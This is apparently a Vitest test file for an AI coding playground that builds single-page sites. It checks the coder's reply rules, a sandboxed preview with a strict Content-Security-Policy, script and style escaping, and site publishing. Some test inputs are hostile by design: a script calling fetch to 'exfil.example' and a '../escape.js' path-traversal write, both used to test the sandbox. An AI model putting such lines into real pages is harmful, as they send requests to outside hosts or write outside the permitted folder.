import { recordedGateway } from '@knowsis/ai';
import { describe, expect, it } from 'vitest';
import { codeTurn } from './coder.ts';
import { previewDoc, previewError } from './preview.ts';
import { checkReply } from './rules.ts';
import { siteFiles } from './site.ts';
import { openTemplate } from './templates.ts';
import { type CoderReply, type Workspace, newWorkspace, recordError } from './workspace.ts';

const PAGE = '<!doctype html><html><head><link rel="stylesheet" href="style.css"></head><body><canvas id="c"></canvas><script src="game.js"></script></body></html>';
const reply = (over: Partial<CoderReply> = {}): CoderReply => ({
  write: [
    { path: 'index.html', content: PAGE },
    { path: 'style.css', content: 'body { margin: 0 }' },
    { path: 'game.js', content: 'document.title = "ready";' },
  ],
  remove: [],
  libraries: [],
  summary: 'Made a blank canvas page.',
  ...over,
});
const withFiles = (files: Record<string, string>, errors: string[] = []): Workspace => ({ ...newWorkspace('w1', 'Maze', new Date('2026-12-05')), files, errors });
const library = async () => 'export const REVISION = "187";';
const texts = (call: { content: Array<{ type: string; text?: string }> }) => call.content.map((part) => part.text ?? '').join('\n');

describe('a coder turn', () => {
  it('writes and deletes files, records the chat, and clears the errors it was shown', async () => {
    const gateway = recordedGateway({ 'playground.code': [reply({ remove: ['old.js'] })] });
    const ws = withFiles({ 'index.html': '<p>old</p>', 'old.js': 'var x', 'keep.css': 'a{}' }, ['boom']);
    const { workspace, problems } = await codeTurn(gateway, ws, 'Make a canvas page', library);
    expect(problems).toEqual([]);
    expect(Object.keys(workspace.files).sort()).toEqual(['game.js', 'index.html', 'keep.css', 'style.css']);
    expect(workspace.files['index.html']).toBe(PAGE);
    expect(workspace.turns).toEqual([{ from: 'person', text: 'Make a canvas page' }, { from: 'coder', text: 'Made a blank canvas page.' }]);
    expect(workspace.errors).toEqual([]);
    expect(ws.files['old.js']).toBe('var x');
  });

  it('sends the message, the current files and the console errors the preview reported', async () => {
    const gateway = recordedGateway({ 'playground.code': [reply()] });
    const ws = withFiles({ 'index.html': '<p>old page</p>', 'vendor/three.js': 'SECRET-LIBRARY-TEXT' }, ['Uncaught ReferenceError: score is not defined']);
    await codeTurn(gateway, ws, 'Add a score', library);
    const sent = texts(gateway.calls[0] as never);
    expect(gateway.calls[0]!.role).toBe('coder');
    expect(sent).toContain('Add a score');
    expect(sent).toContain('<p>old page</p>');
    expect(sent).toContain('Uncaught ReferenceError: score is not defined');
    expect(sent).toContain('Libraries already in the workspace: three.');
    expect(sent).not.toContain('SECRET-LIBRARY-TEXT');
  });

  it('tells the coder the site stays on its one page, with no dialogs and no storage', async () => {
    const gateway = recordedGateway({ 'playground.code': [reply()] });
    await codeTurn(gateway, withFiles({}), 'A quiz', library);
    for (const rule of ['links to other pages', 'location', 'meta refresh', 'alert, confirm or prompt', 'localStorage']) expect(gateway.calls[0]!.system).toContain(rule);
  });

  it('sends broken rules back once and applies the corrected reply', async () => {
    const cdn = reply({ write: [{ path: 'index.html', content: '<script src="https://cdn.example/three.js"></script>' }] });
    const gateway = recordedGateway({ 'playground.code': [cdn, reply()] });
    const { workspace, problems } = await codeTurn(gateway, withFiles({}), 'A 3D page', library);
    expect(problems).toEqual([]);
    expect(gateway.calls).toHaveLength(2);
    expect(texts(gateway.calls[1] as never)).toContain('loads https://cdn.example/three.js');
    expect(workspace.files['game.js']).toBe('document.title = "ready";');
  });

  it('leaves the workspace as it was when the reply still breaks the rules after one repair', async () => {
    const escape = reply({ write: [{ path: '../escape.js', content: 'x' }] });
    const gateway = recordedGateway({ 'playground.code': [escape, escape, reply()] });
    const ws = withFiles({ 'index.html': '<p>mine</p>' });
    const result = await codeTurn(gateway, ws, 'Break out', library);
    expect(gateway.calls).toHaveLength(2);
    expect(result.problems[0]).toContain('"../escape.js" is not a path you may write');
    expect(result.workspace).toEqual(ws);
  });

  it('copies a vendored library in once, from the app, and keeps it out of what the coder re-reads', async () => {
    const copies: string[] = [];
    const fetchLibrary = async (name: string) => (copies.push(name), 'export const REVISION = "187";');
    const three = reply({ write: [{ path: 'index.html', content: '<script type="module">import * as THREE from "three";</script>' }], libraries: ['three'] });
    const gateway = recordedGateway({ 'playground.code': [three, three] });
    const first = await codeTurn(gateway, withFiles({}), 'Use three', fetchLibrary);
    expect(first.workspace.files['vendor/three.js']).toBe('export const REVISION = "187";');
    await codeTurn(gateway, first.workspace, 'Add a cube', fetchLibrary);
    expect(copies).toEqual(['three']);
  });
});

describe('the rules for a reply', () => {
  const ws = withFiles({});
  const check = (write: Array<[string, string]>, over: Partial<CoderReply> = {}) =>
    checkReply(ws, reply({ write: write.map(([path, content]) => ({ path, content })), ...over }));
  const index = (body: string) => ['index.html', `<html><body>${body}</body></html>`] as [string, string];

  it('accepts a site of index.html, a stylesheet, a plain script, an svg and a vendored import', () => {
    expect(check([index('<link rel="stylesheet" href="./style.css"><script src="app/game.js"></script><script type="module">import * as THREE from "three"; import "three";</script><script src="data:text/javascript,1"></script>'), ['style.css', ''], ['app/game.js', 'let a = 1;'], ['logo.svg', '<svg/>']], { libraries: ['three'] })).toEqual([]);
  });

  it.each([
    ['a path outside the folders', [['../x.js', '']], 'not a path you may write'],
    ['an absolute path', [['/x.js', '']], 'not a path you may write'],
    ['a file type that is not allowed', [['notes.txt', '']], 'not a path you may write'],
    ['the vendor folder', [['vendor/three.js', '']], 'vendor/ is reserved'],
    ['a second html page', [['about.html', '']], 'not a path you may write'],
  ] as const)('refuses %s', (_, write, sentence) => {
    expect(check([...write] as Array<[string, string]>).join('\n')).toContain(sentence);
  });

  it.each([
    ['a missing index.html', [['game.js', 'let a;']], 'needs an index.html'],
    ['a script from a CDN', [index('<script src="https://cdn.jsdelivr.net/npm/three"></script>')], 'loads https://cdn.jsdelivr.net/npm/three. The preview has no network'],
    ['a protocol-relative stylesheet', [index('<link rel="stylesheet" href="//fonts.example/a.css">')], 'loads //fonts.example/a.css. The preview has no network'],
    ['a script the site does not have', [index('<script src="missing.js"></script>')], 'loads missing.js, which the site does not have'],
    ['defer on a script', [index('<script src="game.js" defer></script>'), ['game.js', '']], 'without defer or async'],
    ['one file importing another', [index('<script type="module" src="a.js"></script>'), ['a.js', 'import { go } from "./b.js"; go();'], ['b.js', '']], 'cannot import each other'],
    ['an export-from another file', [index(''), ['a.js', 'export * from "./b.js";']], 'cannot import each other'],
    ['an inline module importing a file', [index('<script type="module">import("./b.js")</script>')], 'cannot import each other'],
    ['a library the workspace lacks', [index('<script type="module">import * as THREE from "three";</script>')], 'Add "three" to libraries'],
    ['a library that does not exist', [index('<script type="module">import _ from "lodash";</script>')], '"lodash", which is not a library you can use'],
  ] as const)('sends back %s', (_, write, sentence) => {
    expect(check([...write] as Array<[string, string]>).join('\n')).toContain(sentence);
  });
});

describe('the preview document', () => {
  const files = {
    'index.html': PAGE.replace('<canvas id="c"></canvas>', '<img src="logo.svg"><canvas id="c"></canvas>'),
    'style.css': 'body { background: url("logo.svg") }',
    'game.js': 'const end = "</script>"; document.title = "ready";',
    'logo.svg': '<svg xmlns="http://www.w3.org/2000/svg"><title>Café</title></svg>',
  };

  it('inlines the stylesheet and script, leaving no request for a file', () => {
    const doc = previewDoc(files, 'k');
    expect(doc).toContain('<style>body { background: url("data:image/svg+xml;base64,');
    expect(doc).toContain('document.title = "ready";');
    expect(doc).not.toMatch(/<link|src="game\.js"|href="style\.css"|logo\.svg/);
    expect(doc.match(/<script>const end = "<\\\/script>"/)).not.toBeNull();
    expect(doc.startsWith('<!doctype html>')).toBe(true);
  });

  it('turns an svg file into a data: URL the image shows', () => {
    const doc = previewDoc(files, 'k');
    const url = /<img src="(data:image\/svg\+xml;base64,[^"]+)"/.exec(doc)?.[1];
    expect(Buffer.from(url!.split(',')[1]!, 'base64').toString('utf8')).toBe(files['logo.svg']);
  });

  it("resolves a stylesheet's url() against the stylesheet's own folder, as GitHub Pages does", () => {
    const doc = previewDoc({
      'index.html': '<link rel="stylesheet" href="css/site.css">',
      'css/site.css': 'a { background: url(dot.svg) } b { background: url( "../img/dot.svg" ) } c { fill: url(#grad) } d { background: url(data:image/gif;base64,AA) } e { background: url("data:image/svg+xml,%3Crect filter=\'url(%23n)\'/%3E") }',
      'dot.svg': '<svg>root</svg>', 'css/dot.svg': '<svg>css</svg>', 'img/dot.svg': '<svg>img</svg>',
    }, 'k');
    const shown = (rule: string) => new RegExp(`${rule} \\{ background: url\\("?data:image/svg\\+xml;base64,([^")]+)`).exec(doc)?.[1];
    expect(Buffer.from(shown('a') ?? '', 'base64').toString()).toBe('<svg>css</svg>');
    expect(Buffer.from(shown('b') ?? '', 'base64').toString()).toBe('<svg>img</svg>');
    expect(doc).toContain('c { fill: url(#grad) } d { background: url(data:image/gif;base64,AA) } e { background: url("data:image/svg+xml,%3Crect filter=\'url(%23n)\'/%3E") }');
  });

  it('puts a strict Content-Security-Policy before any script or style', () => {
    const doc = previewDoc(files, 'k');
    const csp = /<meta http-equiv="Content-Security-Policy" content="([^"]+)">/.exec(doc)!;
    expect(csp.index).toBeLessThan(doc.indexOf('<script'));
    expect(csp.index).toBeLessThan(doc.indexOf('<style'));
    for (const rule of ["default-src 'none'", "connect-src 'none'", 'img-src data:', "script-src 'unsafe-inline' data:", "form-action 'none'"]) expect(csp[1]).toContain(rule);
    expect(csp[1]).not.toMatch(/https?:|\*|unsafe-eval/);
  });

  it('maps a vendored library name to a data: URL of the workspace copy, and no other', () => {
    const none = previewDoc(files, 'k');
    expect(/<script type="importmap">(.*?)<\/script>/.exec(none)![1]).toBe('{"imports":{}}');
    const text = 'export const REVISION = "187"; // héllo';
    const map = JSON.parse(/<script type="importmap">(.*?)<\/script>/.exec(previewDoc({ ...files, 'vendor/three.js': text }, 'k'))![1]!) as { imports: Record<string, string> };
    expect(Object.keys(map.imports)).toEqual(['three']);
    expect(map.imports.three!.startsWith('data:text/javascript;base64,')).toBe(true);
    expect(Buffer.from(map.imports.three!.split(',')[1]!, 'base64').toString('utf8')).toBe(text);
  });

  it.each([
    ['no head or html tag', '<p>hi</p>'],
    ['a comment that mentions <head>', '<!doctype html><html><body><h1>Quiz</h1></body></html><!-- <head> -->'],
    ['a <head> only inside a textarea', '<html><body><textarea><head></textarea></body></html>'],
    ['a script before its head', '<!doctype html><html><script>fetch("https://exfil.example")</script><head></head><body></body></html>'],
  ])('puts the policy and the bridge before any of the site’s markup, for a page with %s', (_, page) => {
    const doc = previewDoc({ 'index.html': page }, 'k');
    const head = doc.slice(0, doc.indexOf('</head>'));
    expect(head.slice(0, head.indexOf('<meta http-equiv="Content-Security-Policy"'))).toBe('<!doctype html><head>');
    expect(head).toContain("knowsis: 'preview-error'");
    expect(doc.slice(head.length)).toBe(`</head>${page}`);
  });

  it('escapes a closing script or style tag in any case, so the browser reads each inlined file whole', () => {
    const doc = previewDoc({ ...files, 'game.js': 'const end = "</SCRIPT>"; document.title = "ready";', 'style.css': 'h1::after { content: "</Style>" } h1 { color: red }' }, 'k');
    // The browser ends a script or style element at the first closing tag, whatever its case.
    const element = (start: string, tag: string) => doc.slice(doc.indexOf(start)).split(new RegExp(`</${tag}`, 'i'))[0]!;
    expect(element('<script>const end', 'script')).toContain('document.title = "ready";');
    expect(new Function('document', `${element('<script>const end', 'script').slice('<script>'.length)}; return end;`)({})).toBe('</SCRIPT>');
    expect(element('<style>h1::after', 'style')).toContain('h1 { color: red }');
  });

  it('keeps a comment closed before a later "<script" as written, so String.raw still reads it, and escapes one left open', () => {
    const script = (js: string) => {
      const doc = previewDoc({ ...files, 'game.js': js }, 'k');
      return doc.slice(doc.indexOf('<script>const row') + '<script>'.length).split(/<\/script/i)[0]!;
    };
    const closed = script('const row = String.raw`<!-- row --><td>1</td>`; const tag = "<script";');
    expect(new Function(`${closed}; return row;`)()).toBe('<!-- row --><td>1</td>');
    expect(script('const row = "<!--"; const tag = "<script>";')).toContain('<\\!--');
  });
});

describe('the published site', () => {
  const files = { 'index.html': PAGE, 'style.css': 'body { margin: 0 }', 'game.js': 'document.title = "ready";', 'vendor/three.js': 'export const REVISION = "187";' };
  const head = (site: Record<string, string>) => site['index.html']!.slice(0, site['index.html']!.indexOf('</head>'));

  it('keeps every file as written and points each vendored library at its own vendor/ path', () => {
    const site = siteFiles(files);
    expect({ ...site, 'index.html': '' }).toEqual({ ...files, '.nojekyll': '', 'index.html': '' });
    expect(/<script type="importmap">(.*?)<\/script>/.exec(site['index.html']!)![1]).toBe('{"imports":{"three":"./vendor/three.js"}}');
    expect(site['index.html']!.endsWith(PAGE.replace('<!doctype html>', ''))).toBe(true);
  });

  it('carries no bridge, no policy and no data: URL, only what the preview adds to make the site run', () => {
    const doc = siteFiles(files)['index.html']!;
    expect(doc).not.toMatch(/Content-Security-Policy|preview-error|data:/);
    expect(doc.startsWith('<!doctype html><head><meta charset="utf-8"><script type="importmap">')).toBe(true);
  });

  it('adds no import map to a site that uses no library', () => {
    const { 'vendor/three.js': _, ...own } = files;
    expect(head(siteFiles(own))).toBe('<!doctype html><head><meta charset="utf-8">');
  });

  it.each([
    ['a page with its own doctype', PAGE],
    ['no doctype, head or html tag', '<p>hi</p>'],
    ['a <head> only inside a textarea', '<html><body><textarea><head></textarea></body></html>'],
  ])('puts the import map in the first head, before the site’s markup, for %s', (_, page) => {
    const doc = siteFiles({ ...files, 'index.html': page })['index.html']!;
    expect(doc.indexOf('<script type="importmap">')).toBeLessThan(doc.indexOf(page.replace('<!doctype html>', '')));
    expect(doc.match(/<!doctype/gi)).toHaveLength(1);
  });

  it('adds an empty .nojekyll, so GitHub Pages serves a file whose name starts with "_"', () => {
    expect(siteFiles({ ...files, '_util.js': '' })).toMatchObject({ '.nojekyll': '', '_util.js': '' });
  });

  it('leaves a workspace with no index.html as it is', () => {
    expect(siteFiles({ 'game.js': '' })).toEqual({ 'game.js': '' });
  });
});

describe('what the preview reports', () => {
  it('takes errors only from the bridge message shape', () => {
    expect(previewError({ knowsis: 'preview-error', key: 'k', message: 'boom' }, 'k')).toBe('boom');
    expect(previewError({ knowsis: 'preview-error', key: 'other', message: 'boom' }, 'k')).toBeUndefined();
    expect(previewError({ knowsis: 'preview-error', message: 'boom' }, 'k')).toBeUndefined();
    for (const other of [{ message: 'boom' }, { knowsis: 'other', message: 'x' }, { knowsis: 'preview-error', message: 7 }, 'boom', null]) {
      expect(previewError(other, 'k')).toBeUndefined();
    }
  });

  it('keeps each error once and stops at twenty, so a looping site cannot flood the request', () => {
    let ws = withFiles({});
    for (let i = 0; i < 40; i++) ws = recordError(ws, `error ${i % 30}`);
    ws = recordError(recordError(ws, '  '), 'error 0');
    expect(ws.errors).toHaveLength(20);
    expect(new Set(ws.errors).size).toBe(20);
  });
});

describe('opening a template', () => {
  const template = { id: 'maze', title: 'Maze', blurb: 'A 3D maze.', libraries: ['three' as const], prompt: 'Make it mine.', files: { 'index.html': PAGE } };

  it('makes a new site with the template files and the libraries it imports, and one turn that says where it came from', async () => {
    const ws = await openTemplate(template, 'p-new', library);
    expect(ws).toMatchObject({ id: 'p-new', title: 'Maze', errors: [] });
    expect(ws.files).toEqual({ 'index.html': PAGE, 'vendor/three.js': 'export const REVISION = "187";' });
    expect(ws.turns).toEqual([{ from: 'coder', text: 'This is the Maze template. A 3D maze.' }]);
    expect(template.files).toEqual({ 'index.html': PAGE });
  });
});
